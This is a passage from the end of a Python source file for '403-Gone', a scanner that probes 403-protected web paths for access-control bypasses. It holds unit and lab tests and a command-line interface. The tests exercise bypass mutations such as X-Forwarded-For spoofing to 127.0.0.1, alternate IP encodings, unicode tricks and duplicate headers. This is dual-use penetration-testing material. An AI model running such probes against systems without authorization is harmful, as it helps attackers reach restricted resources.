        body = b"<form><input type=\"password\" name=\"password\"></form>"
        self.assertEqual(self._label(HttpResponse(status=200, body=body)), SEM_LOGIN)

    def test_maintenance(self):
        self.assertEqual(self._label(HttpResponse(status=200, body=b"Down for maintenance")), SEM_MAINTENANCE)

    def test_rate_limit(self):
        self.assertEqual(self._label(HttpResponse(status=429, body=b"slow down")), SEM_RATE_LIMIT)

    def test_empty(self):
        self.assertEqual(self._label(HttpResponse(status=200, body=b"")), SEM_EMPTY)

    def test_fp_set_membership(self):
        self.assertIn(SEM_HOMEPAGE, FP_LABELS)
        self.assertNotIn(SEM_TARGET_LIKE, FP_LABELS)

    def test_soft_block_in_similarity_seam_is_deny_not_target(self):
        # Regression: a 2xx whose body is 0.90-0.95 similar to the original 403 deny
        # page used to fall through to TARGET_LIKE (a false bypass) because the deny
        # cutoff was 0.95 while the homepage/sibling cutoffs were 0.90. It must now
        # be labelled DENY_PAGE.
        deny = (b"<html><head><title>403 Forbidden</title></head><body>"
                b"<h1>Access Denied</h1><p>Your request to this resource was blocked by the "
                b"application security policy. You do not have permission to view this page. If "
                b"you believe this is an error, please contact your system administrator and "
                b"provide the reference identifier below. This incident has been logged for "
                b"review by the security operations team.</p></body></html>")
        soft = deny.replace(b"blocked", b"denied").replace(b"operations team", b"operations staff")
        sim = body_similarity(deny, soft)
        self.assertTrue(0.90 < sim <= 0.95, "fixture must sit in the seam, got %.4f" % sim)
        c = Calibration()
        c.homepage_body = _HOMEPAGE
        c.homepage_fp = Fingerprint.from_response(HttpResponse(status=200, body=_HOMEPAGE))
        c.random_body = _NOTFOUND
        c.random_fp = Fingerprint.from_response(HttpResponse(status=404, body=_NOTFOUND))
        c.baseline_body = deny
        resp = HttpResponse(status=200, body=soft)
        self.assertEqual(c.classify_semantics(resp, Fingerprint.from_response(resp))[0], SEM_DENY)

    def test_baseline_body_stability_helper(self):
        # Stable: identical, and same-after-volatile-token-normalization.
        self.assertTrue(baseline_body_stable(_FORBIDDEN, _FORBIDDEN))
        vol_a = b"<p>Forbidden</p><!-- req 550e8400-e29b-41d4-a716-446655440000 -->"
        vol_b = b"<p>Forbidden</p><!-- req 123e4567-e89b-12d3-a456-426614174000 -->"
        self.assertTrue(baseline_body_stable(vol_a, vol_b))
        # Unstable: two 403 bodies with no meaningful overlap.
        self.assertFalse(baseline_body_stable(
            b"<html><body>alpha bravo charlie delta echo foxtrot</body></html>",
            b"<html><body>zulu yankee xray whiskey victor uniform</body></html>"))


class HypothesisHistoryTests(unittest.TestCase):
    def test_bump_records_history(self):
        h = Hypothesis("H1", "s", ["path"], 0.5)
        self.assertEqual(h.prior, 0.5)
        self.assertEqual(len(h.confidence_history), 1)
        h.bump(0.2, "saw evidence")
        self.assertAlmostEqual(h.confidence, 0.7)
        self.assertIn("saw evidence", h.supporting_evidence)
        self.assertEqual(len(h.confidence_history), 2)
        h.bump(-0.3, "contradicted")
        self.assertIn("contradicted", h.contradicting_evidence)

    def test_snapshot_and_diff(self):
        eng = HypothesisEngine()
        eng.hyps["H1"] = Hypothesis("H1", "s", ["path"], 0.5)
        before = eng.snapshot()
        eng.update_for_family("path", 0.2, "evidence")
        after = eng.snapshot()
        self.assertNotEqual(before["H1"], after["H1"])
        self.assertIn("H1", HypothesisEngine.diff_states(before, after))


class BudgetTests(unittest.TestCase):
    def test_global_budget(self):
        b = Budget(3, 100)
        for _ in range(3):
            self.assertTrue(b.can_spend("x"))
            b.spend("x")
        self.assertFalse(b.can_spend("x"))

    def test_per_target_budget(self):
        b = Budget(100, 2)
        b.spend("a"); b.spend("a")
        self.assertFalse(b.can_spend("a"))
        self.assertTrue(b.can_spend("b"))

    def test_atomic_threaded(self):
        b = Budget(1000, 1000)
        def worker():
            for _ in range(100):
                if b.can_spend("t"):
                    b.spend("t")
        threads = [threading.Thread(target=worker) for _ in range(8)]
        for t in threads:
            t.start()
        for t in threads:
            t.join()
        self.assertEqual(b.global_used, 800)


class CircuitBreakerTests(unittest.TestCase):
    def test_trips_on_consecutive_failures(self):
        cb = CircuitBreaker(trip_threshold=3)
        for _ in range(3):
            cb.record(503, None)
        self.assertTrue(cb.tripped)

    def test_backoff_on_429(self):
        cb = CircuitBreaker()
        cb.record(429, None)
        self.assertGreater(cb.backoff, 0.0)

    def test_recovers_on_success(self):
        cb = CircuitBreaker(trip_threshold=5)
        cb.record(503, None)
        cb.record(200, None)
        self.assertFalse(cb.tripped)


class ClusteringTests(unittest.TestCase):
    def test_cluster_groups_by_root_cause(self):
        cfg = ScanConfig()
        scanner = Scanner(cfg, build_engine(cfg))
        t = parse_target("https://x.com/admin")

        def mk(root, state, conf, mutation):
            ev = Evidence(
                finding_id="X", target=t.url, timestamp="", technique_id="T-PATH",
                technique_name="Path", family="path", mutation=mutation, request_method="GET",
                request_target=t.url, request_headers=[], http_version="HTTP/1.1",
                canonical_status=403, response_status=200, response_headers=[], response_length=1,
                body_hash="h", content_type="text/html", title="", redirect_location="",
                replay_results=[], causality_results=[], minimal_condition="path", confidence=conf,
                severity=SEV_LOW, state=state, reason="", root_cause=root, why_it_matters="",
                false_positive_checks=[], technology_signals=[], hypothesis_before="",
                hypothesis_after="", research_sources=[], reproduction_curl="", limitations="")
            return ev
        findings = [mk("Path normalization", STATE_LIKELY, CONF_HIGH, "a"),
                    mk("Path normalization", STATE_CONFIRMED, CONF_CONFIRMED, "b"),
                    mk("Header trust", STATE_LIKELY, CONF_HIGH, "c")]
        primary, clusters = scanner._cluster(findings)
        self.assertEqual(len(primary), 2)  # two root causes
        lead = [p for p in primary if p.root_cause == "Path normalization"][0]
        self.assertEqual(lead.state, STATE_CONFIRMED)  # strongest leads
        self.assertIn("a", lead.variants)              # weaker becomes a variant


class RedactionEvidenceTests(unittest.TestCase):
    def test_evidence_headers_redacted(self):
        cfg = ScanConfig()
        scanner = Scanner(cfg, build_engine(cfg))
        t = parse_target("https://x.com/admin")
        ctx = ScanContext(target=t, cfg=cfg, engine=scanner.engine)
        ctx.hypotheses.seed([], ctx.calib, [], t)
        mut = Mutation("T-IP", "ip", "XFF", HttpRequest(
            method="GET", raw_target="/admin",
            headers=[("Authorization", "Bearer secrettoken"), ("Cookie", "sid=abc")]), "ip")
        resp = HttpResponse(status=200, body=_secret_body("admin"),
                            headers=[("Set-Cookie", "sid=abc; Path=/")])
        fp = Fingerprint.from_response(resp)
        ev = scanner._build_evidence(ctx, mut, resp, fp, STATE_LIKELY, CONF_HIGH, SEV_MEDIUM,
                                     "r", [], [], [], "ip", semantic_label=SEM_TARGET_LIKE)
        hdrs = dict(ev.request_headers)
        self.assertEqual(hdrs.get("Authorization"), "<redacted>")
        self.assertEqual(hdrs.get("Cookie"), "<redacted>")
        self.assertNotIn("secrettoken", ev.reproduction_curl)


class MutationCatalogTests(unittest.TestCase):
    def test_ipv4_alt_forms(self):
        forms = dict(ipv4_alt_forms("127.0.0.1"))
        self.assertEqual(forms["decimal"], "2130706433")
        self.assertIn("hex", forms)
        self.assertIn("short-127.1", forms)

    def test_ipv6_forms(self):
        forms = dict(ipv6_forms("::1"))
        self.assertEqual(forms["compressed"], "::1")
        self.assertIn("v4-mapped", forms)

    def test_fullwidth_nfkc_roundtrip(self):
        enc = fullwidth_encode("secret")
        decoded = urllib.parse.unquote(enc)
        self.assertEqual(unicodedata.normalize("NFKC", decoded), "secret")
        self.assertNotEqual(enc, "secret")

    def test_gen_ip_deep_adds_altforms(self):
        t = parse_target("https://x.com/admin")
        setattr(t, "_deep", True)
        muts = gen_ip(t)
        blob = " ".join(m.request.header_value("X-Forwarded-For") or "" for m in muts)
        self.assertIn("2130706433", blob)
        self.assertIn("::1", blob)

    def test_gen_ip_shallow_no_altforms(self):
        t = parse_target("https://x.com/admin")
        setattr(t, "_deep", False)
        muts = gen_ip(t)
        blob = " ".join(m.request.header_value("X-Forwarded-For") or "" for m in muts)
        self.assertNotIn("2130706433", blob)

    def test_gen_method_deep_casing(self):
        t = parse_target("https://x.com/admin")
        setattr(t, "_deep", True)
        methods = {m.request.method for m in gen_method(t, unsafe=False)}
        self.assertIn("get", methods)  # lowercase casing diagnostic

    def test_gen_hopbyhop_duplicate(self):
        t = parse_target("https://x.com/admin")
        muts = gen_hopbyhop(t)
        dup = [m for m in muts if m.request.headers.count(("X-Forwarded-For", "127.0.0.1")) >= 1
               and len([h for h in m.request.headers if h[0] == "X-Forwarded-For"]) == 2]
        self.assertTrue(dup, "no conflicting duplicate XFF mutation produced")

    def test_gen_host_deep_conflicting(self):
        t = parse_target("https://x.com/admin")
        setattr(t, "_deep", True)
        muts = gen_host(t)
        self.assertTrue(any(m.request.absolute_form for m in muts))


class NormalizationTests(unittest.TestCase):
    def test_masks_uuid(self):
        a = b"id 550e8400-e29b-41d4-a716-446655440000 end"
        b = b"id 550e8400-e29b-41d4-a716-ffffffffffff end"
        self.assertTrue(normalized_equal(a, b))

    def test_masks_request_id_and_epoch(self):
        a = b"<p>request_id: abc123XYZ_-9</p> ts 1700000000000"
        b = b"<p>request_id: zzz999QQQ_-1</p> ts 1699999999999"
        self.assertTrue(normalized_equal(a, b))

    def test_distinct_pages_not_equal(self):
        self.assertFalse(normalized_equal(b"the secret admin panel", b"the public homepage"))

    def test_normalized_sha_stable(self):
        a = b"x request_id: AAAA1111 y"
        b = b"x request_id: BBBB2222 y"
        self.assertEqual(normalized_sha(a), normalized_sha(b))


class _FakeSock:
    """Minimal socket stand-in: yields queued chunks, then behaves like a keep-alive
    connection that never sends EOF (recv blocks -> we raise timeout)."""
    def __init__(self, chunks):
        self.chunks = list(chunks)
        self.recv_calls = 0

    def sendall(self, d): pass
    def settimeout(self, t): pass
    def recv(self, n):
        self.recv_calls += 1
        if self.chunks:
            return self.chunks.pop(0)
        raise socket.timeout()

    def close(self): pass


class TransportFramingTests(unittest.TestCase):
    def _rt(self):
        return RawTransport(timeout=1.0)

    def test_content_length_no_stall(self):
        body = b"hello"
        resp = (b"HTTP/1.1 200 OK\r\nContent-Length: 5\r\nConnection: keep-alive\r\n\r\n" + body)
        sock = _FakeSock([resp])
        data = self._rt()._recv_message(sock)
        parsed = _parse_raw_response(data, 0.0, None)
        self.assertEqual(parsed.status, 200)
        self.assertEqual(parsed.body, body)
        self.assertLessEqual(sock.recv_calls, 2)  # did not spin waiting for EOF

    def test_chunked_terminates(self):
        resp = (b"HTTP/1.1 200 OK\r\nTransfer-Encoding: chunked\r\n\r\n"
                b"5\r\nhello\r\n0\r\n\r\n")
        sock = _FakeSock([resp])
        data = self._rt()._recv_message(sock)
        parsed = _parse_raw_response(data, 0.0, None)
        self.assertEqual(parsed.status, 200)
        self.assertEqual(parsed.body, b"hello")

    def test_head_no_body(self):
        resp = b"HTTP/1.1 200 OK\r\nContent-Length: 99\r\n\r\n"
        sock = _FakeSock([resp])
        data = self._rt()._recv_message(sock, head_only=True)
        parsed = _parse_raw_response(data, 0.0, None)
        self.assertEqual(parsed.status, 200)


class PerFamilyBudgetTests(unittest.TestCase):
    def test_cap_enforced(self):
        cfg = ScanConfig(per_family_cap=5)
        scanner = Scanner(cfg, build_engine(cfg))
        t = parse_target("https://x.com/admin")
        sel = select_techniques(ScanContext(target=t, cfg=cfg, engine=scanner.engine,
                                            hypotheses=_seeded_hyps(t, cfg)))
        muts = scanner._generate(ScanContext(target=t, cfg=cfg, engine=scanner.engine,
                                             hypotheses=_seeded_hyps(t, cfg)), sel)
        from collections import Counter
        counts = Counter(m.family for m in muts)
        for fam, n in counts.items():
            self.assertLessEqual(n, 5, "family %s exceeded cap: %d" % (fam, n))


def _seeded_hyps(t, cfg):
    he = HypothesisEngine()
    he.seed([], Calibration(), [], t)
    return he


class EliteLabTests(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.lab = LabServer()
        cls.lab.start()
        cls.cfg = _lab_config()

    @classmethod
    def tearDownClass(cls):
        cls.lab.stop()

    def _scan(self, scn):
        scanner = Scanner(self.cfg, build_engine(self.cfg))
        return scanner.scan_target(parse_target(self.lab.url(scn), "http"))

    def test_unicode_confirmed(self):
        ok, d = _evaluate_scenario("unicode", STATE_CONFIRMED, self._scan("unicode"))
        self.assertTrue(ok, d)

    def test_ipv4alt_bypass(self):
        ok, d = _evaluate_scenario("ipv4alt", None, self._scan("ipv4alt"))
        self.assertTrue(ok, d)

    def test_ipv6_bypass(self):
        ok, d = _evaluate_scenario("ipv6", None, self._scan("ipv6"))
        self.assertTrue(ok, d)

    def test_hopbyhop_bypass(self):
        ok, d = _evaluate_scenario("hopbyhop", None, self._scan("hopbyhop"))
        self.assertTrue(ok, d)

    def test_dynamiccdn_confirmed_despite_volatile_body(self):
        rep = self._scan("dynamiccdn")
        ok, d = _evaluate_scenario("dynamiccdn", STATE_CONFIRMED, rep)
        self.assertTrue(ok, d)

    def test_redundant_clusters(self):
        ok, d = _evaluate_scenario("redundant", "CLUSTER", self._scan("redundant"))
        self.assertTrue(ok, d)

    def test_incidental_ablation(self):
        # build a combo (path + necessary XFF + incidental Origin) against the combo
        # backend (which ignores Origin) and prove the causality classification.
        t = parse_target(self.lab.url("combo"), "http")
        scanner = Scanner(self.cfg, build_engine(self.cfg))
        ctx = ScanContext(target=t, cfg=self.cfg, engine=scanner.engine)
        ctx.calib.baseline_fp = Fingerprint.from_response(HttpResponse(status=403, body=_FORBIDDEN))
        # discover the combo response fingerprint
        req = HttpRequest(method="GET", raw_target="/combo/secret/",
                          headers=[("X-Forwarded-For", "127.0.0.1"),
                                   ("Origin", "http://localhost")])
        resp = scanner.engine.send(t, req)
        self.assertEqual(resp.status, 200, "combo precondition failed")
        combo_fp = Fingerprint.from_response(resp)
        combo = Mutation("T-COMBO", "path+ip", "path + XFF + Origin", req, "path+ip")
        minimal, abl = scanner._ablate(ctx, combo, combo_fp)
        cls = {c["component"]: c["classification"] for c in abl}
        self.assertEqual(cls.get("path"), "NECESSARY")
        self.assertEqual(cls.get("X-Forwarded-For"), "NECESSARY")
        self.assertIn(cls.get("Origin"), ("INCIDENTAL", "NOT_NECESSARY", "CORRELATED"))
        self.assertNotIn("Origin", minimal)  # minimal condition excludes the incidental var


class InvariantTests(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.lab = LabServer()
        cls.lab.start()
        cls.cfg = _lab_config()

    @classmethod
    def tearDownClass(cls):
        cls.lab.stop()

    def _scan(self, scn, **over):
        cfg = _lab_config()
        for k, v in over.items():
            setattr(cfg, k, v)
        scanner = Scanner(cfg, build_engine(cfg))
        return scanner.scan_target(parse_target(self.lab.url(scn), "http"))

    def test_inv1_non403_baseline_skipped(self):
        # root "/" is 200 -> not eligible -> never a confirmed bypass
        scanner = Scanner(self.cfg, build_engine(self.cfg))
        rep = scanner.scan_target(parse_target("http://127.0.0.1:%d/" % self.lab.port, "http"))
        self.assertFalse(rep.eligible)
        self.assertEqual(len(rep.findings), 0)

    def test_inv2_unstable_not_confirmed(self):
        rep = self._scan("unstable")
        self.assertTrue(any(s in rep.skip_reason for s in ("UNSTABLE",)) or
                        all(f.state != STATE_CONFIRMED for f in rep.findings))

    def test_inv3_homepage_not_confirmed(self):
        rep = self._scan("homepage")
        self.assertFalse(any(f.state in (STATE_CONFIRMED, STATE_LIKELY) for f in rep.findings))

    def test_inv4_login_not_confirmed(self):
        rep = self._scan("loginredir")
        self.assertFalse(any(f.state in (STATE_CONFIRMED, STATE_LIKELY) for f in rep.findings))

    def test_inv5_spa_not_confirmed(self):
        rep = self._scan("spa")
        self.assertFalse(any(f.state in (STATE_CONFIRMED, STATE_LIKELY) for f in rep.findings))

    def test_inv6_replayfail_not_confirmed(self):
        rep = self._scan("replayflap")
        self.assertFalse(any(f.state == STATE_CONFIRMED for f in rep.findings))

    def test_inv8_unsafe_requires_optin(self):
        rep = self._scan("method", unsafe_methods=False)
        # no finding should rest on a state-changing method when opt-in is off
        for f in rep.findings:
            self.assertNotIn(f.request_method, ("POST", "PUT", "PATCH", "DELETE", "NOT-A-METHOD"))

    def test_inv9_http2_not_falsely_supported(self):
        # when httpx is absent, no HTTP/2 mutation is generated
        t = parse_target("https://x.com/a")
        muts = gen_version(t, http2=True)
        if not _HAVE_HTTPX:
            self.assertFalse(any(m.use_http2 for m in muts))
        else:
            self.assertTrue(any(m.use_http2 for m in muts))

    def test_inv10_redaction(self):
        self.assertEqual(redact_header("Cookie", "a=b"), "<redacted>")

    def test_inv11_budget_not_exceeded(self):
        cfg = _lab_config()
        cfg.max_requests = 40
        scanner = Scanner(cfg, build_engine(cfg))
        scanner.scan_target(parse_target(self.lab.url("case"), "http"))
        self.assertLessEqual(scanner.engine.budget.global_used, 40)

    def test_inv12_dedup(self):
        t = parse_target("https://x.com/admin")
        muts = gen_path(t) + gen_path(t)
        keys = {m.dedup_key() for m in muts}
        self.assertLess(len(keys), len(muts))

    def test_inv14_reproducible_classification(self):
        # same deterministic scenario scanned twice yields the same lead state
        s1 = self._scan("case")
        s2 = self._scan("case")
        st1 = [f.state for f in s1.findings if f.state == STATE_CONFIRMED]
        st2 = [f.state for f in s2.findings if f.state == STATE_CONFIRMED]
        self.assertEqual(bool(st1), bool(st2))


def run_self_test(verbose: bool = False) -> int:
    print_banner()
    sprint(C.BOLD + "SELF-TEST - offline unit tests + adversarial FP corpus + live lab subset" + C.RESET)
    sprint("")
    loader = unittest.TestLoader()
    suite = unittest.TestSuite()
    for cls in (EncodingTests, UrlTests, PrivateHostTests, RedactionTests, FingerprintTests,
                TechTests, ClassifierTests, SeverityConfidenceTests, MutationTests,
                OutputTests, HtmlReportTests, ResearchRegistryTests, SemanticTests, HypothesisHistoryTests,
                BudgetTests, CircuitBreakerTests, ClusteringTests, RedactionEvidenceTests,
                MutationCatalogTests, NormalizationTests, TransportFramingTests,
                PerFamilyBudgetTests, LabLiveTests, EliteLabTests, InvariantTests):
        suite.addTests(loader.loadTestsFromTestCase(cls))
    runner = unittest.TextTestRunner(verbosity=2 if verbose else 1, stream=sys.stdout)
    result = runner.run(suite)
    return 0 if result.wasSuccessful() else 1

# =============================================================================
# SECTION 28. CLI + input collection + main
# =============================================================================
def _parse_header_opt(values: List[str]) -> List[Tuple[str, str]]:
    out: List[Tuple[str, str]] = []
    for item in values or []:
        if ":" in item:
            k, v = item.split(":", 1)
            out.append((k.strip(), v.strip()))
    return out


def collect_targets(args: argparse.Namespace) -> List[str]:
    targets: List[str] = []
    for u in (args.url or []):
        targets.append(u)
    if args.list:
        try:
            with open(args.list, "r", encoding="utf-8", errors="replace") as fh:
                for line in fh:
                    line = line.strip()
                    if line and not line.startswith("#"):
                        targets.append(line)
        except OSError as e:
            sprint(C.RED + "Could not read target list: " + str(e) + C.RESET)
    if not targets and not sys.stdin.isatty():
        try:
            for line in sys.stdin:
                line = line.strip()
                if line and not line.startswith("#"):
                    targets.append(line)
        except Exception:
            pass
    # dedup preserving order
    seen = set()
    uniq = []
    for t in targets:
        if t not in seen:
            seen.add(t)
            uniq.append(t)
    return uniq


def build_parser() -> argparse.ArgumentParser:
    p = argparse.ArgumentParser(
        prog="403gone.py",
        description="403-Gone - Deep 403 Investigation & Validation Engine (authorized use only).",
        epilog="Examples:\n"
               "  python3 403gone.py -u https://example.com/admin\n"
               "  python3 403gone.py -l targets.txt --deep --markdown -o report.md\n"
               "  cat targets.txt | python3 403gone.py --json -o out.json\n"
               "  python3 403gone.py --self-test\n"
               "  python3 403gone.py --lab",
        formatter_class=argparse.RawDescriptionHelpFormatter,
    )
    modes = p.add_argument_group("modes")
    modes.add_argument("--self-test", action="store_true", help="run offline unit tests + live lab subset")
    modes.add_argument("--lab", action="store_true", help="run the in-process 18-scenario lab end to end")
    modes.add_argument("--research", action="store_true", help="show the brain view (hypotheses/selection) per target")
    modes.add_argument("--version", action="store_true", help="print version and exit")

    inp = p.add_argument_group("input")
    inp.add_argument("-u", "--url", action="append", help="single target URL (repeatable)")
    inp.add_argument("-l", "--list", help="file of target URLs (one per line)")

    req = p.add_argument_group("request")
    req.add_argument("-H", "--header", action="append", default=[], help="extra header 'Name: value' (repeatable)")
    req.add_argument("--cookie", help="Cookie header value to send")
    req.add_argument("--proxy", help="HTTP proxy host:port")
    req.add_argument("--timeout", type=float, default=DEFAULT_TIMEOUT, help="per-request timeout seconds")
    req.add_argument("--retries", type=int, default=DEFAULT_RETRIES, help="transport retries")
    req.add_argument("--rate", type=float, default=0.0, help="min seconds between requests per host")
    req.add_argument("--concurrency", type=int, default=DEFAULT_CONCURRENCY, help="concurrent targets")
    req.add_argument("--max-requests", type=int, default=DEFAULT_GLOBAL_BUDGET, help="global request budget")
    req.add_argument("--per-target-budget", type=int, default=DEFAULT_PER_TARGET_BUDGET, help="per-target budget")
    req.add_argument("--http2", action="store_true", help="include HTTP/2 differential axis (needs httpx)")
    req.add_argument("--unsafe-methods", action="store_true",
                     help="opt-in to state-changing methods (empty bodies; behaviour evidence only)")
    req.add_argument("--verify-tls", action="store_true", help="verify TLS certificates (default: off)")
    req.add_argument("--allow-private", action="store_true", help="allow scanning private/loopback hosts")
    req.add_argument("--scheme", default="https", choices=["https", "http"], help="default scheme for scheme-less targets")

    inv = p.add_argument_group("investigation")
    inv.add_argument("--deep", action="store_true", help="broader, evidence-backed coverage + combinations")
    inv.add_argument("--quick", action="store_true", help="rapid triage (top techniques only)")
    inv.add_argument("--technique", action="append", default=[], help="restrict to technique family/id (repeatable)")
    inv.add_argument("--exclude", action="append", default=[], help="exclude technique family/id (repeatable)")
    inv.add_argument("--replay", type=int, default=REPLAY_STANDARD, help="confirmation replays for candidates")

    out = p.add_argument_group("output")
    out.add_argument("--json", action="store_true", help="emit JSON")
    out.add_argument("--jsonl", action="store_true", help="emit JSONL (one finding per line)")
    out.add_argument("--markdown", action="store_true", help="emit Markdown")
    out.add_argument("--csv", action="store_true", help="emit CSV (findings, context-rich)")
    out.add_argument("--html", action="store_true",
                     help="emit a self-contained HTML report (open in a browser)")
    out.add_argument("-o", "--output", help="write chosen structured format to file")
    out.add_argument("--log-csv", help="write the FULL per-probe investigation log (every "
                                       "technique + transition) to this CSV file")
    out.add_argument("--verbose", action="store_true", help="verbose output")
    out.add_argument("--quiet", "-q", action="store_true",
                     help="suppress the live per-technique progress stream (stderr)")
    out.add_argument("--no-progress", action="store_true",
                     help="alias for --quiet (no live progress)")
    out.add_argument("--no-banner", action="store_true", help="do not print the logo/notice")
    out.add_argument("--no-color", action="store_true", help="disable ANSI colour")
    return p


def _write_output(args: argparse.Namespace, reports: List[TargetReport]) -> None:
    payload = None
    if args.json:
        payload = to_json(reports)
    elif args.jsonl:
        payload = to_jsonl(reports)
    elif args.markdown:
        payload = to_markdown(reports)
    elif args.csv:
        payload = to_csv(reports)
    elif args.html:
        payload = to_html(reports)
        ok, errs = validate_html(payload)   # self-validate before writing/emitting
        if not ok:
            eprint(C.RED + "HTML report failed validation: " + "; ".join(errs[:5]) + C.RESET)
    if payload is None:
        return
    if args.output:
        try:
            # csv.writer already emits \r\n line terminators; newline="" stops the
            # text layer adding a second \r (which shows as blank rows in Excel).
            nl = "" if args.csv else None
            with open(args.output, "w", encoding="utf-8", newline=nl) as fh:
                fh.write(payload)
            eprint(C.GREEN + "Wrote " + args.output + C.RESET)
        except OSError as e:
            eprint(C.RED + "Could not write output: " + str(e) + C.RESET)
    else:
        sprint(payload)


def main(argv: Optional[List[str]] = None) -> int:
    args = build_parser().parse_args(argv)
    if args.no_color:
        C.disable()
    if args.version:
        sprint(__product__ + " v" + __version__)
        return 0
    if args.self_test:
        return run_self_test(verbose=args.verbose)
    if args.lab:
        return run_lab(verbose=args.verbose)

    targets = collect_targets(args)
    if not targets:
        build_parser().print_help()
        sprint("")
        sprint(C.YELLOW + "No targets supplied. Use -u, -l, or pipe via stdin." + C.RESET)
        return 2

    extra_headers = _parse_header_opt(args.header)
    if args.cookie:
        extra_headers.append(("Cookie", args.cookie))

    quiet = args.quiet or args.no_progress
    cfg = ScanConfig(
        timeout=args.timeout, retries=args.retries, rate=args.rate,
        concurrency=max(1, args.concurrency), max_requests=args.max_requests,
        per_target_budget=args.per_target_budget, deep=args.deep, quick=args.quick,
        unsafe_methods=args.unsafe_methods, http2=args.http2, verify_tls=args.verify_tls,
        allow_private=args.allow_private, proxy=args.proxy, replay=max(0, args.replay),
        verbose=args.verbose, extra_headers=extra_headers,
        only_techniques=[t.strip() for t in (args.technique or [])],
        exclude_techniques=[t.strip() for t in (args.exclude or [])],
        default_scheme=args.scheme, progress=not quiet, quiet=quiet,
    )

    structured = args.json or args.jsonl or args.markdown or args.csv or args.html
    # banner + notice always print (to stderr) so the logo shows in every mode,
    # including when structured output is streamed to stdout.
    if not args.no_banner:
        print_banner("stderr")
        print_notice("stderr")

    reports = scan_targets(targets, cfg)

    # terminal rendering (unless a structured format is being streamed to stdout)
    if not (structured and not args.output):
        for r in reports:
            render_terminal(r, cfg)
            if args.research:
                render_research(r)

    if structured:
        _write_output(args, reports)
    if args.log_csv:
        try:
            with open(args.log_csv, "w", encoding="utf-8", newline="") as fh:
                fh.write(to_investigation_csv(reports))
            eprint(C.GREEN + "Wrote full investigation log -> " + args.log_csv + C.RESET)
        except OSError as e:
            eprint(C.RED + "Could not write --log-csv: " + str(e) + C.RESET)

    # exit code: 2 if any confirmed/likely/method-evidence finding, else 0
    actionable = any(
        f.state in (STATE_CONFIRMED, STATE_LIKELY, STATE_METHOD_EVIDENCE)
        for r in reports for f in r.findings
    )
    return 2 if actionable else 0


if __name__ == "__main__":
    try:
        sys.exit(main())
    except KeyboardInterrupt:
        sprint("\n" + C.YELLOW + "Interrupted." + C.RESET)
        sys.exit(130)
